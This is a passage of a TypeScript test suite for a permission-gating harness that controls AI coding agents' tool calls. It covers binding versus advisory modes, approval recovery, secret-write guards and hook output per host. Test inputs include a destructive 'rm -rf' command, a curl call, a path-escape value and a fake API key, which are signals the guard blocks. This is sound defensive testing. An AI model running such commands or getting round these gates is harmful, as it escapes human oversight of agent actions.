  it("returns safe defaults when no profile is supplied", () => {
    expect(harnessEnforcementConfig()).toEqual(defaultHarnessEnforcementConfig);
  });

  it("is binding by default for new profiles and profile misses", () => {
    expect(defaultHarnessEnforcementConfig.mode).toBe("binding");
    expect(harnessEnforcementConfig().mode).toBe("binding");
    expect(harnessEnforcementConfig().externalMcpPosture).toBe("deny-rewrite");
  });

  it("derives toggles from a profile's rules", () => {
    const dataset = createDemoDataset();
    const profile = dataset.harnessProfiles[0]!;
    profile.rules.requireHubForTools = false;
    profile.rules.blockRawCredentials = false;
    const config = harnessEnforcementConfig(profile);
    expect(config.requireHubForExternalTools).toBe(false);
    expect(config.guardSecretWrites).toBe(false);
    expect(config.guardMemoryWrites).toBe(true);
    expect(config.guardSkillWrites).toBe(false);
    expect(config.mode).toBe("binding");
  });

  it("threads the pinned operating mode name from profile.rules.mode", () => {
    const dataset = createDemoDataset();
    const profile = dataset.harnessProfiles[0]!;
    profile.rules.mode = "read-only";
    expect(harnessEnforcementConfig(profile).modeName).toBe("read-only");
  });

  it.each([
    [undefined, "deny-rewrite"],
    ["ask", "ask"],
    ["deny-rewrite", "deny-rewrite"]
  ] as const)("resolves externalMcpPosture %s", (posture, expected) => {
    const profile = createDemoDataset().harnessProfiles[0]!;
    profile.rules.externalMcpPosture = posture;
    expect(harnessEnforcementConfig(profile).externalMcpPosture).toBe(expected);
  });

  it("omits modeName when no mode is pinned (config stays byte-identical for mode-less profiles)", () => {
    const dataset = createDemoDataset();
    const profile = dataset.harnessProfiles[0]!;
    delete (profile.rules as { mode?: string }).mode;
    expect(harnessEnforcementConfig(profile)).not.toHaveProperty("modeName");
    expect(harnessEnforcementConfig()).not.toHaveProperty("modeName");
  });

  it.each([
    ["hub-owned", true],
    ["advisory", false],
    [undefined, false]
  ] as const)("derives guardSkillWrites from skillsMode %s", (skillsMode, expected) => {
    const dataset = createDemoDataset();
    const profile = structuredClone(dataset.harnessProfiles[0]!);
    profile.rules = { ...profile.rules, skillsMode } as typeof profile.rules & { skillsMode?: "hub-owned" | "advisory" };
    expect(harnessEnforcementConfig(profile).guardSkillWrites).toBe(expected);
  });

  it("defaults a profile to binding when enforcement is unset", () => {
    const dataset = createDemoDataset();
    const profile = structuredClone(dataset.harnessProfiles[0]!);
    delete profile.rules.enforcement;
    expect(harnessEnforcementConfig(profile).mode).toBe("binding");
  });

  it("preserves explicitly advisory profiles", () => {
    const dataset = createDemoDataset();
    const profile = structuredClone(dataset.harnessProfiles[0]!);
    profile.rules.enforcement = "advisory";
    expect(harnessEnforcementConfig(profile).mode).toBe("advisory");
  });

  it("opts into binding when the profile sets enforcement:\"binding\"", () => {
    const dataset = createDemoDataset();
    const profile = dataset.harnessProfiles[0]!;
    profile.rules.enforcement = "binding";
    expect(harnessEnforcementConfig(profile).mode).toBe("binding");
  });

  // Posture precedence: hub profile (authoritative) > user default > built-in floor.
  describe("default-mode precedence", () => {
    it("uses the supplied user default when no profile exists", () => {
      expect(harnessEnforcementConfig(undefined, { mode: "advisory" }).mode).toBe("advisory");
      expect(harnessEnforcementConfig(undefined, { mode: "binding" }).mode).toBe("binding");
    });

    it("falls back to the binding floor when no profile and no user default are given", () => {
      expect(harnessEnforcementConfig(undefined, {}).mode).toBe("binding");
      expect(harnessEnforcementConfig(undefined, { mode: undefined }).mode).toBe("binding");
    });

    it("uses the user default when the profile sets no explicit enforcement", () => {
      const dataset = createDemoDataset();
      const profile = structuredClone(dataset.harnessProfiles[0]!);
      delete profile.rules.enforcement;
      expect(harnessEnforcementConfig(profile, { mode: "advisory" }).mode).toBe("advisory");
    });

    it("lets an explicit profile posture WIN over the user default (hub is authoritative)", () => {
      const dataset = createDemoDataset();
      const bindingProfile = structuredClone(dataset.harnessProfiles[0]!);
      bindingProfile.rules.enforcement = "binding";
      // User default says advisory, but the hub profile says binding -> profile wins.
      expect(harnessEnforcementConfig(bindingProfile, { mode: "advisory" }).mode).toBe("binding");

      const advisoryProfile = structuredClone(dataset.harnessProfiles[0]!);
      advisoryProfile.rules.enforcement = "advisory";
      // And the reverse: hub flips to advisory, overriding a binding local default.
      expect(harnessEnforcementConfig(advisoryProfile, { mode: "binding" }).mode).toBe("advisory");
    });

    it("still derives the non-mode toggles from the profile regardless of the default", () => {
      const dataset = createDemoDataset();
      const profile = structuredClone(dataset.harnessProfiles[0]!);
      profile.rules.requireHubForTools = false;
      profile.rules.blockRawCredentials = false;
      delete profile.rules.enforcement;
      const config = harnessEnforcementConfig(profile, { mode: "advisory" });
      expect(config.mode).toBe("advisory");
      expect(config.requireHubForExternalTools).toBe(false);
      expect(config.guardSecretWrites).toBe(false);
      expect(config.guardMemoryWrites).toBe(true);
    });
  });
});

// ---------------------------------------------------------------------
// parseEnforcementMode (user-controlled default from env)
// ---------------------------------------------------------------------
describe("parseEnforcementMode", () => {
  it.each([
    ["advisory", "advisory"],
    ["binding", "binding"],
    ["  Advisory  ", "advisory"],
    ["BINDING", "binding"]
  ])("parses %j -> %j (trimmed, case-insensitive)", (raw, expected) => {
    expect(parseEnforcementMode(raw)).toBe(expected);
  });

  it.each([
    [undefined],
    [""],
    ["   "],
    ["yolo"],
    ["off"],
    ["advisoryy"]
  ])("returns undefined for the invalid/unset value %j", (raw) => {
    expect(parseEnforcementMode(raw as string | undefined)).toBeUndefined();
  });
});

// ---------------------------------------------------------------------
// applyEnforcementPosture (explicit advisory downgrade path)
// ---------------------------------------------------------------------
describe("applyEnforcementPosture", () => {
  const input = baseInput({ toolName: "Bash" });
  const advisory = advisoryConfig;
  const deny: HarnessPreToolDecision = {
    permission: "deny",
    category: "local-inspection-block",
    reason: "destructive_shell: targets a broad path",
    persist: true
  };
  const ask: HarnessPreToolDecision = {
    permission: "ask",
    category: "ungoverned-external",
    reason: "route through the hub",
    persist: true
  };
  const allow: HarnessPreToolDecision = { permission: "allow", category: "local-allow", reason: "ok", persist: false };

  it("returns the decision unchanged under binding mode", () => {
    expect(applyEnforcementPosture(deny, bindingConfig, input)).toBe(deny);
    expect(applyEnforcementPosture(ask, bindingConfig, input)).toBe(ask);
  });

  it("passes an allow through unchanged under advisory mode (never manufactures a gate)", () => {
    expect(applyEnforcementPosture(allow, advisory, input)).toBe(allow);
  });

  it("downgrades a heuristic deny to an audited advisory-allow under advisory mode", () => {
    const out = applyEnforcementPosture(deny, advisory, input);
    expect(out.permission).toBe("allow");
    expect(out.category).toBe("advisory-allow");
    expect(out.advisoryRecommendation).toBe("deny");
    expect(out.recommendedCategory).toBe("local-inspection-block");
    expect(out.persist).toBe(true);
    expect(out.event?.decision).toBe("allow");
    expect(out.event?.metadata?.advisory).toBe(true);
    expect(out.event?.metadata?.advisoryRecommendation).toBe("block");
  });

  it("downgrades a heuristic ask, recording needs_approval as the recommendation", () => {
    const out = applyEnforcementPosture(ask, advisory, input);
    expect(out.permission).toBe("allow");
    expect(out.advisoryRecommendation).toBe("ask");
    expect(out.event?.metadata?.advisoryRecommendation).toBe("needs_approval");
  });

  // Push-only active-mode surfacing: name the mode in the advisory prefix so the downgrade reads
  // as "this ran because mode <name> is advisory", not a generic non-enforcement note.
  it("prefixes the advisory downgrade with the active mode name when one is pinned", () => {
    const out = applyEnforcementPosture(deny, { ...advisory, modeName: "yolo" }, input);
    expect(out.reason.startsWith("[advisory: mode yolo] ")).toBe(true);
    expect(out.event?.metadata?.advisory).toBe(true);
  });

  it("keeps the bare [advisory] prefix when no mode is pinned (byte-identical to prior behavior)", () => {
    const out = applyEnforcementPosture(deny, advisory, input);
    expect(out.reason.startsWith("[advisory] ")).toBe(true);
    expect(out.reason).not.toContain("[advisory: mode");
  });

  it("downgrades a secret-scan-cap deny to an audited advisory under advisory mode", () => {
    const capDeny: HarnessPreToolDecision = {
      permission: "deny",
      category: "secret-scan-cap-guard",
      reason: "content exceeds the local inspection cap; scanned prefix is clean",
      persist: true
    };
    const out = applyEnforcementPosture(capDeny, advisory, input);
    expect(out.permission).toBe("allow");
    expect(out.category).toBe("advisory-allow");
    expect(out.recommendedCategory).toBe("secret-scan-cap-guard");
    expect(out.event?.metadata?.advisory).toBe(true);
  });

  it("keeps a secret-write-guard deny binding even under advisory mode", () => {
    const secretDeny: HarnessPreToolDecision = {
      permission: "deny",
      category: "secret-write-guard",
      reason: "raw credential value in assigned content",
      persist: true
    };
    expect(applyEnforcementPosture(secretDeny, advisory, input)).toBe(secretDeny);
  });

  it("keeps a hard governed-block binding even under advisory mode (never silently allows a denial)", () => {
    const governedBlock: HarnessPreToolDecision = {
      permission: "deny",
      category: "governed-block",
      reason: "forbidden by policy",
      persist: true
    };
    expect(applyEnforcementPosture(governedBlock, advisory, input)).toBe(governedBlock);
  });

  it.each([
    {
      posture: "binding",
      shape: "opaque",
      config: bindingConfig,
      outageInput: baseInput({
        cwd: "/repo",
        toolName: "github__push_branch",
        toolInput: { branch: "posture-test" }
      }),
      expected: "binding"
    },
    {
      posture: "binding",
      shape: "inert",
      config: bindingConfig,
      outageInput: baseInput({
        cwd: "/repo",
        toolName: "custom_local_tool",
        toolInput: { query: "status" }
      }),
      expected: "binding"
    },
    {
      posture: "advisory",
      shape: "opaque",
      config: advisory,
      outageInput: baseInput({
        cwd: "/repo",
        toolName: "github__push_branch",
        toolInput: { branch: "posture-test" }
      }),
      expected: "binding"
    },
    {
      posture: "advisory",
      shape: "inert",
      config: advisory,
      outageInput: baseInput({
        cwd: "/repo",
        toolName: "custom_local_tool",
        toolInput: { query: "status" }
      }),
      expected: "advisory-allow"
    },
    {
      posture: "yolo",
      shape: "opaque",
      config: { ...advisory, modeName: "yolo" },
      outageInput: baseInput({
        cwd: "/repo",
        toolName: "github__push_branch",
        toolInput: { branch: "posture-test" }
      }),
      expected: "advisory-allow"
    },
    {
      posture: "yolo",
      shape: "inert",
      config: { ...advisory, modeName: "yolo" },
      outageInput: baseInput({
        cwd: "/repo",
        toolName: "custom_local_tool",
        toolInput: { query: "status" }
      }),
      expected: "advisory-allow"
    }
  ])("applies the hub-outage split for $posture posture and an $shape call", ({ config, outageInput, expected }) => {
    const offlineDeny = harnessUnreachableDecision(outageInput.toolName ?? "");
    const out = applyEnforcementPosture(offlineDeny, config, outageInput);
    if (expected === "binding") {
      expect(out).toBe(offlineDeny);
      return;
    }
    expect(out).toMatchObject({
      permission: "allow",
      category: "advisory-allow",
      advisoryRecommendation: "deny",
      recommendedCategory: "hub-unreachable",
      persist: true,
      event: {
        decision: "allow",
        metadata: {
          advisory: true,
          advisoryRecommendation: "block",
          recommendedCategory: "hub-unreachable"
        }
      }
    });
    expect(out.reason).toContain("hub was unreachable");
    expect(out.reason).toContain("no external, destructive, credential, or sensitive-path signal");
  });

  it("keeps the plain-name inert outage branch reachable from dataset-free classification", () => {
    const toolName = "custom_local_tool";
    const toolInput = { query: "status" };
    expect(quickClassifyHarnessPreTool(toolName, toolInput, advisory)).toEqual({
      kind: "needs-dataset",
      normalizedToolName: toolName
    });

    const outageInput = baseInput({ cwd: "/repo", toolName, toolInput });
    expect(applyEnforcementPosture(harnessUnreachableDecision(toolName), advisory, outageInput)).toMatchObject({
      permission: "allow",
      category: "advisory-allow",
      recommendedCategory: "hub-unreachable"
    });
  });

  it.each([
    ["explicit connector shape", { toolName: "github__push_branch", toolInput: { branch: "posture-test" } }],
    ["network reach", { toolName: "custom_local_tool", toolInput: { command: "curl localhost" } }],
    ["destructive verb", { toolName: "custom_local_tool", toolInput: { command: "rm -rf ./build" } }],
    ["credential smell", { toolName: "custom_local_tool", toolInput: { api_key: "FAKE_TEST_VALUE" } }],
    ["sensitive or escaping path", { toolName: "custom_local_tool", toolInput: { path: "../outside.txt" } }]
  ] as const)("keeps an otherwise-inert outage binding when it has a %s", (_signal, shape) => {
    const outageInput = baseInput({ cwd: "/repo", ...shape });
    const offlineDeny = harnessUnreachableDecision(shape.toolName);
    expect(applyEnforcementPosture(offlineDeny, advisory, outageInput)).toBe(offlineDeny);
  });

  it.each([
    ["absent", undefined],
    ["null", null],
    ["string", "status"],
    ["array", ["status"]]
  ] as Array<[string, unknown]>)("fails closed for %s hub-outage toolInput", (_shape, toolInput) => {
    const outageInput = baseInput({ cwd: "/repo", toolName: "custom_local_tool", toolInput });
    const offlineDeny = harnessUnreachableDecision(outageInput.toolName ?? "");
    expect(applyEnforcementPosture(offlineDeny, advisory, outageInput)).toBe(offlineDeny);
  });

  it("keeps secret-write-guard binding even under advisory mode", () => {
    const secretWrite: HarnessPreToolDecision = {
      permission: "deny",
      category: "secret-write-guard",
      reason: "raw credential path",
      persist: true
    };
    expect(applyEnforcementPosture(secretWrite, advisory, input)).toBe(secretWrite);
  });

  it("downgrades skill-write-guard under advisory mode", () => {
    const skillWrite: HarnessPreToolDecision = {
      permission: "deny",
      category: "skill-write-guard",
      reason: "hub-owned skill path",
      requiredAction: "use_hub_skill",
      persist: true
    };
    const out = applyEnforcementPosture(skillWrite, advisory, input);
    expect(out.permission).toBe("allow");
    expect(out.category).toBe("advisory-allow");
    expect(out.recommendedCategory).toBe("skill-write-guard");
    expect(out.event?.metadata?.requiredAction).toBe("use_hub_skill");
  });

  it("keeps a decision binding under advisory mode when it is user-preference-bound", () => {
    const out = applyEnforcementPosture(deny, advisory, input, { userPreferenceBound: true });
    expect(out).toBe(deny);
  });
});

// ---------------------------------------------------------------------
// Renderers
// ---------------------------------------------------------------------
const denyDecision: HarnessPreToolDecision = {
  permission: "deny",
  category: "governed-block",
  reason: "blocked by policy",
  persist: true
};
const askDecision: HarnessPreToolDecision = {
  permission: "ask",
  category: "ungoverned-external",
  reason: "route through the hub",
  governedRewrite: {
    tool: "hub_invoke_tool",
    input: {
      toolName: "github.push_branch",
      toolInput: { repo: "avenox/serai", branch: "main", force: false }
    },
    confidence: "exact"
  },
  persist: true
};
const allowDecision: HarnessPreToolDecision = {
  permission: "allow",
  category: "local-allow",
  reason: "ok",
  persist: false
};
const advisoryAllowDecision: HarnessPreToolDecision = {
  permission: "allow",
  category: "advisory-allow",
  reason: "[advisory] destructive_shell would have blocked this",
  advisoryRecommendation: "deny",
  recommendedCategory: "local-inspection-block",
  persist: true
};
const skillWriteDecision: HarnessPreToolDecision = {
  permission: "deny",
  category: "skill-write-guard",
  reason: "skills are hub-owned; use hub skill improve <slug>",
  requiredAction: "use_hub_skill",
  persist: true
};
const fleetBoundaryDenyDecision: HarnessPreToolDecision = {
  permission: "deny",
  category: "lane-claim-write-guard",
  reason: "Stay inside the lane's explicit claims and retry.",
  requiredAction: "stay_in_lane_claims",
  persist: true
};

// P2.B5: a governed needs_approval (collapsed to permission "deny" — Codex has no binding
// ask) carrying its machine-readable recovery.
const approvalRecoveryDecision: HarnessPreToolDecision = {
  permission: "deny",
  category: "governed-needs-approval",
  reason: "github.push_branch is gated (write); approval is required before the agent can run it. Request approval through the hub, then retry.",
  requiredAction: "request_approval",
  recovery: {
    action: "request_approval",
    toolName: "github.push_branch",
    risk: "write",
    command: "hub invoke-tool --tool github.push_branch --input '<json>' --json",
    resumeHandle: "<resumeHandle>",
    resumeCommand: "hub invocation-resume --handle <resumeHandle> --json",
    retryCommand: "hub invoke-tool --tool github.push_branch --input '<json>' --approvalId <approvalId> --json"
  },
  persist: true
};

describe("capability recovery reason ordering", () => {
  it("keeps hard-deny remediation last and carries no Coach cite on any decision (HUBREV-P4 / P0-15)", () => {
    const deniedReasons = [
      JSON.parse(renderClaudeCodePreTool(fleetBoundaryDenyDecision).stdout).hookSpecificOutput.permissionDecisionReason,
      JSON.parse(renderCodexPreTool(fleetBoundaryDenyDecision).stdout).reason,
      JSON.parse(renderHermesPreTool(fleetBoundaryDenyDecision).stdout).hookSpecificOutput.permissionDecisionReason,
      JSON.parse(renderCodexPermissionRequest(fleetBoundaryDenyDecision).stdout).hookSpecificOutput.decision.message
    ] as string[];
    expect(deniedReasons).toEqual(Array(4).fill(fleetBoundaryDenyDecision.reason));
    expect(deniedReasons.every((reason) => !reason.includes("Coach:"))).toBe(true);

    const askReasons = [
      JSON.parse(renderClaudeCodePreTool(askDecision).stdout).hookSpecificOutput.permissionDecisionReason,
      JSON.parse(renderCodexPreTool(askDecision).stdout).reason,
      JSON.parse(renderHermesPreTool(askDecision).stdout).hookSpecificOutput.permissionDecisionReason,
      JSON.parse(renderCodexPermissionRequest(askDecision).stdout).hookSpecificOutput.decision.message
    ] as string[];
    // The ask reason is the decision's own reason (plus Codex's approval suffix); the per-call
    // Coach cite that used to trail it on every gated call is gone.
    expect(askReasons.every((reason) => !reason.includes("Coach:"))).toBe(true);
    expect(askReasons.every((reason) => reason.includes(askDecision.reason))).toBe(true);
  });
});

describe("renderClaudeCodePreTool", () => {
  it("emits nothing for allow (never overrides the user's own permission prompts)", () => {
    expect(renderClaudeCodePreTool(allowDecision)).toEqual({ stdout: "", exitCode: 0 });
  });

  it("emits a deny permissionDecision with the reason", () => {
    const out = renderClaudeCodePreTool(denyDecision);
    expect(out.exitCode).toBe(0);
    const body = JSON.parse(out.stdout);
    expect(body.hookSpecificOutput).toEqual({
      hookEventName: "PreToolUse",
      permissionDecision: "deny",
      permissionDecisionReason: "blocked by policy"
    });
  });

  it("maps ask to permissionDecision 'ask'", () => {
    const body = JSON.parse(renderClaudeCodePreTool(askDecision).stdout);
    expect(body.hookSpecificOutput.permissionDecision).toBe("ask");
    expect(body.hookSpecificOutput.governedRewrite).toEqual(askDecision.governedRewrite);
    expect(body.hookSpecificOutput.permissionDecisionReason.split("\n")[0]).toBe(
      '`hub_invoke_tool({"toolName":"github.push_branch","toolInput":{"repo":"avenox/serai","branch":"main","force":false}})`'
    );
  });

  it("renders skill-write-guard as a deny with the redirect reason intact", () => {
    const body = JSON.parse(renderClaudeCodePreTool(skillWriteDecision).stdout);
    expect(body.hookSpecificOutput.permissionDecision).toBe("deny");
    expect(body.hookSpecificOutput.permissionDecisionReason).toContain("hub skill improve <slug>");
  });
});

describe("renderCodexPreTool", () => {
  it("emits nothing for allow", () => {
    expect(renderCodexPreTool(allowDecision)).toEqual({ stdout: "", exitCode: 0 });
  });

  it("signals a block with exit 2 + stderr + a decision body", () => {
    const out = renderCodexPreTool(denyDecision);
    expect(out.exitCode).toBe(2);
    expect(out.stderr).toBe("blocked by policy");
    expect(JSON.parse(out.stdout)).toEqual({ decision: "block", reason: "blocked by policy" });
  });

  it("fails closed on needs_approval — a binding block, since Codex has no binding ask (R7)", () => {
    const out = renderCodexPreTool(askDecision);
    // Was exit 0 (advisory ask Codex ignores); now a binding block so the gate holds.
    expect(out.exitCode).toBe(2);
    const body = JSON.parse(out.stdout) as {
      decision: string;
      reason: string;
      governedRewrite: NonNullable<HarnessPreToolDecision["governedRewrite"]>;
    };
    expect(body.decision).toBe("block");
    expect(body.governedRewrite).toEqual(askDecision.governedRewrite);
    expect(body.reason.split("\n")[0]).toBe(
      "`hub invoke-tool --tool github.push_branch --input '{\"repo\":\"avenox/serai\",\"branch\":\"main\",\"force\":false}' --json`"
    );
    expect(body.reason).toContain("route through the hub");
    expect(body.reason).toMatch(/approval via the hub/i);
    expect(out.stderr).toBe(body.reason);
  });

  it("guards oversized rewrite rendering while retaining the full structured arguments", () => {
    const oversized = "x".repeat(GOVERNED_REWRITE_RENDER_BUDGET + 200);
    const decision: HarnessPreToolDecision = {
      ...askDecision,
      governedRewrite: {
        tool: "hub_invoke_tool",
        input: { toolName: "github.push_branch", toolInput: { payload: oversized } },
        confidence: "exact"
      }
    };
    const out = renderCodexPreTool(decision);
    const body = JSON.parse(out.stdout) as {
      reason: string;
      governedRewrite: NonNullable<HarnessPreToolDecision["governedRewrite"]>;
    };
    const firstLine = body.reason.split("\n")[0] ?? "";

    expect(firstLine).toContain(`${GOVERNED_REWRITE_RENDER_BUDGET}-character rendering budget`);
    expect(firstLine).toContain("original args object");
    expect(firstLine.length).toBeLessThan(GOVERNED_REWRITE_RENDER_BUDGET + 400);
    expect(body.governedRewrite.input).toHaveProperty("toolInput", { payload: oversized });
  });

  // P2.B5: the block is a checkpoint, not a dead end — machine-readable recovery rides
  // the stdout body AND the prose reason (the only channel a thin exit-code runner shows).
  it("ships machine-readable approval recovery on a governed needs_approval", () => {
    const out = renderCodexPreTool(approvalRecoveryDecision);
    expect(out.exitCode).toBe(2);
    const body = JSON.parse(out.stdout) as { decision: string; reason: string; recovery?: Record<string, string> };
    expect(body.decision).toBe("block");
    expect(body.recovery).toEqual(approvalRecoveryDecision.recovery);
    expect(body.reason).toContain("hub invocation-resume --handle <resumeHandle>");
    expect(body.reason.indexOf("hub invocation-resume")).toBeLessThan(body.reason.indexOf("--approvalId <approvalId>"));
    expect(out.stderr).toBe(body.reason);
  });

  it("keeps a plain deny recovery-free — there is nothing to recover", () => {
    const body = JSON.parse(renderCodexPreTool(denyDecision).stdout) as Record<string, unknown>;
    expect(body.recovery).toBeUndefined();
    expect(body.reason).toBe("blocked by policy");
  });

  it("renders skill-write-guard as a binding exit-2 block with the redirect reason intact", () => {
    const out = renderCodexPreTool(skillWriteDecision);
    expect(out.exitCode).toBe(2);
    expect(out.stderr).toContain("hub skill improve <slug>");
    expect(JSON.parse(out.stdout)).toMatchObject({
      decision: "block",
      reason: expect.stringContaining("hub skill improve <slug>")
    });
  });
});

describe("renderCodexPermissionRequest (dogfood-recon R7)", () => {
  it("allows when the hub policy allows, so the user is not double-prompted", () => {
    const out = renderCodexPermissionRequest(allowDecision);
    expect(out.exitCode).toBe(0); // the decision lives in the body, not the exit code
    const body = JSON.parse(out.stdout) as { hookSpecificOutput: { hookEventName: string; decision: { behavior: string; message: string } } };
    expect(body.hookSpecificOutput.hookEventName).toBe("PermissionRequest");
    expect(body.hookSpecificOutput.decision.behavior).toBe("allow");
  });

  it("denies when the hub blocks, carrying the reason", () => {
    const body = JSON.parse(renderCodexPermissionRequest(denyDecision).stdout) as {
      hookSpecificOutput: { decision: { behavior: string; message: string } };
    };
    expect(body.hookSpecificOutput.decision.behavior).toBe("deny");
    expect(body.hookSpecificOutput.decision.message).toBe("blocked by policy");
  });

  it("denies needs_approval and points the agent at the hub", () => {
    const body = JSON.parse(renderCodexPermissionRequest(askDecision).stdout) as {
      hookSpecificOutput: { decision: { behavior: string; message: string } };
    };
    expect(body.hookSpecificOutput.decision.behavior).toBe("deny");
    expect(body.hookSpecificOutput.decision.message).toContain("route through the hub");
    expect(body.hookSpecificOutput.decision.message).toMatch(/approval via the hub/i);
  });

  it("ABSTAINS on an advisory-allow so Codex native prompt still fires", () => {
    expect(renderCodexPermissionRequest(advisoryAllowDecision)).toEqual({ stdout: "", exitCode: 0 });
  });

  it("pins the byte-exact allowed PermissionRequest envelope", () => {
    expect(renderCodexPermissionRequest(allowDecision)).toEqual({
      stdout:
        '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","message":"ok"}}}\n',
      exitCode: 0
    });
  });

  it("ABSTAINS on a mirror-backed allow so Codex native prompt still fires", () => {
    expect(
      renderCodexPermissionRequest({
        ...allowDecision,
        category: "governed-allow",
        authoritySource: "mirror",
        persist: true
      })
    ).toEqual({ stdout: "", exitCode: 0 });
  });

  it("still renders mirror-backed deny and ask decisions", () => {
    const deny = JSON.parse(renderCodexPermissionRequest({ ...denyDecision, authoritySource: "mirror" }).stdout) as {
      hookSpecificOutput: { decision: { behavior: string } };
    };
    expect(deny.hookSpecificOutput.decision.behavior).toBe("deny");

    const ask = JSON.parse(renderCodexPermissionRequest({ ...askDecision, authoritySource: "mirror" }).stdout) as {
      hookSpecificOutput: { decision: { behavior: string } };
    };
    expect(ask.hookSpecificOutput.decision.behavior).toBe("deny");
  });

  it("P2.B5: carries the exact recovery commands in the deny message on a governed needs_approval", () => {
    const body = JSON.parse(renderCodexPermissionRequest(approvalRecoveryDecision).stdout) as {
      hookSpecificOutput: { decision: { behavior: string; message: string } };
    };
    expect(body.hookSpecificOutput.decision.behavior).toBe("deny");
    expect(body.hookSpecificOutput.decision.message).toContain("hub invocation-resume --handle <resumeHandle>");
    expect(body.hookSpecificOutput.decision.message.indexOf("hub invocation-resume"))
      .toBeLessThan(body.hookSpecificOutput.decision.message.indexOf("--approvalId <approvalId>"));
  });
});

describe("renderHermesPreTool", () => {
  it("emits nothing for allow (never overrides the runtime's own permission prompt)", () => {
    expect(renderHermesPreTool(allowDecision)).toEqual({ stdout: "", exitCode: 0 });
  });

  it("binds a deny with exit 2 + stderr + a self-describing decision body", () => {
    const out = renderHermesPreTool(denyDecision);
    expect(out.exitCode).toBe(2);
    expect(out.stderr).toBe("blocked by policy");
    const body = JSON.parse(out.stdout);
    expect(body.hookSpecificOutput).toMatchObject({
      hookEventName: "PreToolUse",
      permissionDecision: "deny",
      permissionDecisionReason: "blocked by policy"
    });
  });

  it("honours a real ask (exit 0 checkpoint, carries requiredAction/category for routing)", () => {
    const out = renderHermesPreTool({
      permission: "ask",
      category: "ungoverned-external",
      reason: "route through the hub",
      requiredAction: "route_tool_through_hub",
      persist: true
    });
    // Unlike Codex, Hermes can pause for approval — ask stays a non-bricking checkpoint.
    expect(out.exitCode).toBe(0);
    expect(out.stderr).toBeUndefined();
    const body = JSON.parse(out.stdout);
    expect(body.hookSpecificOutput.permissionDecision).toBe("ask");
    expect(body.hookSpecificOutput.requiredAction).toBe("route_tool_through_hub");
    expect(body.hookSpecificOutput.category).toBe("ungoverned-external");
    expect(out).toEqual({
      stdout:
        '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"route through the hub","requiredAction":"route_tool_through_hub","category":"ungoverned-external"}}\n',
      exitCode: 0
    });
  });

  it("P2.B5: carries machine-readable recovery so middleware can open the approval and retry", () => {
    const body = JSON.parse(renderHermesPreTool(approvalRecoveryDecision).stdout) as {
      hookSpecificOutput: { recovery?: Record<string, string> };
    };
    expect(body.hookSpecificOutput.recovery).toEqual(approvalRecoveryDecision.recovery);
  });

  it("renders skill-write-guard as a deny with category and requiredAction for middleware", () => {
    const out = renderHermesPreTool(skillWriteDecision);
    expect(out.exitCode).toBe(2);
    expect(out.stderr).toContain("hub skill improve <slug>");
    const body = JSON.parse(out.stdout);
    expect(body.hookSpecificOutput).toMatchObject({
      permissionDecision: "deny",
      category: "skill-write-guard",
      requiredAction: "use_hub_skill",
      permissionDecisionReason: expect.stringContaining("hub skill improve <slug>")
    });
  });
});

describe("renderPreToolOutput", () => {
  it("routes codex to the codex renderer", () => {
    expect(renderPreToolOutput("codex", denyDecision).exitCode).toBe(2);
  });
  it("routes claude-code to the claude renderer", () => {
    expect(renderPreToolOutput("claude-code", denyDecision).exitCode).toBe(0);
    expect(JSON.parse(renderPreToolOutput("claude-code", denyDecision).stdout).hookSpecificOutput.permissionDecision).toBe("deny");
  });
  it.each(["hermes", "openclaw"] as const)("routes %s to the hermes renderer (binding deny via exit 2)", (surface) => {
    const out = renderPreToolOutput(surface, denyDecision);
    expect(out.exitCode).toBe(2);
    expect(JSON.parse(out.stdout).hookSpecificOutput.permissionDecision).toBe("deny");
  });
  it("lets hermes honour a real ask (exit 0), where codex would force a block (exit 2)", () => {
    expect(renderPreToolOutput("hermes", askDecision).exitCode).toBe(0);
    expect(renderPreToolOutput("codex", askDecision).exitCode).toBe(2);
  });
});

// A-HENF-1 (night-1002): the per-surface renderers left harness-enforcement.ts for
// harness-hook-output.ts and the hub-outage classifier for harness-hub-outage.ts. Every row below
// was captured on the pre-split source and pins the EXACT bytes each host reads (stdout, exit code,
// stderr and its absence), so any later change to a hook wire contract is a visible literal diff.
describe("hook wire bytes per surface (A-HENF-1 pin)", () => {
  const decisions: Record<string, HarnessPreToolDecision> = {
    "local allow": allowDecision,
    "advisory allow": advisoryAllowDecision,
    "advisory allow with teach block": {
      ...advisoryAllowDecision,
      governedRewrite: askDecision.governedRewrite,
      showGovernedTeachBlock: true
    },
    "host-native allow": {
      permission: "allow",
      category: "host-native-allow",
      reason: "host permissions apply",
      persist: false
    },
    "mirror-backed governed allow": {
      ...allowDecision,
      category: "governed-allow",
      authoritySource: "mirror",
      persist: true
    },
    "deny": denyDecision,
    "ask with exact rewrite": askDecision,
    "ask with connection rewrite": {
      ...askDecision,
      governedRewrite: {
        tool: "hub_invoke_tool",
        input: { connectionRef: "conn_github", providerToolName: "GITHUB_CREATE_ISSUE", toolInput: { title: "it's open" } },
        confidence: "name-unresolved"
      }
    },
    "governed needs_approval with recovery": approvalRecoveryDecision,
    "hub unreachable": harnessUnreachableDecision("github.push_branch"),
    "hub unreachable, advisory, opaque call": applyEnforcementPosture(
      harnessUnreachableDecision("github__push_branch"),
      advisoryConfig,
      baseInput({ cwd: "/repo", toolName: "github__push_branch", toolInput: { branch: "posture-test" } })
    ),
    "hub unreachable, advisory, inert call": applyEnforcementPosture(
      harnessUnreachableDecision("custom_local_tool"),
      advisoryConfig,
      baseInput({ cwd: "/repo", toolName: "custom_local_tool", toolInput: { query: "status" } })
    )
  };

  const WIRE: Record<string, {
    claudeCode: HarnessHookOutput;
    codex: HarnessHookOutput;
    hermes: HarnessHookOutput;
    permissionRequest: HarnessHookOutput;
  }> = {
    "local allow": {
      claudeCode: { stdout: '', exitCode: 0 },
      codex: { stdout: '', exitCode: 0 },
      hermes: { stdout: '', exitCode: 0 },
      permissionRequest: { stdout: '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","message":"ok"}}}\n', exitCode: 0 }
    },
    "advisory allow": {
      claudeCode: { stdout: '', exitCode: 0 },
      codex: { stdout: '', exitCode: 0 },
      hermes: { stdout: '', exitCode: 0 },
      permissionRequest: { stdout: '', exitCode: 0 }
    },
    "advisory allow with teach block": {
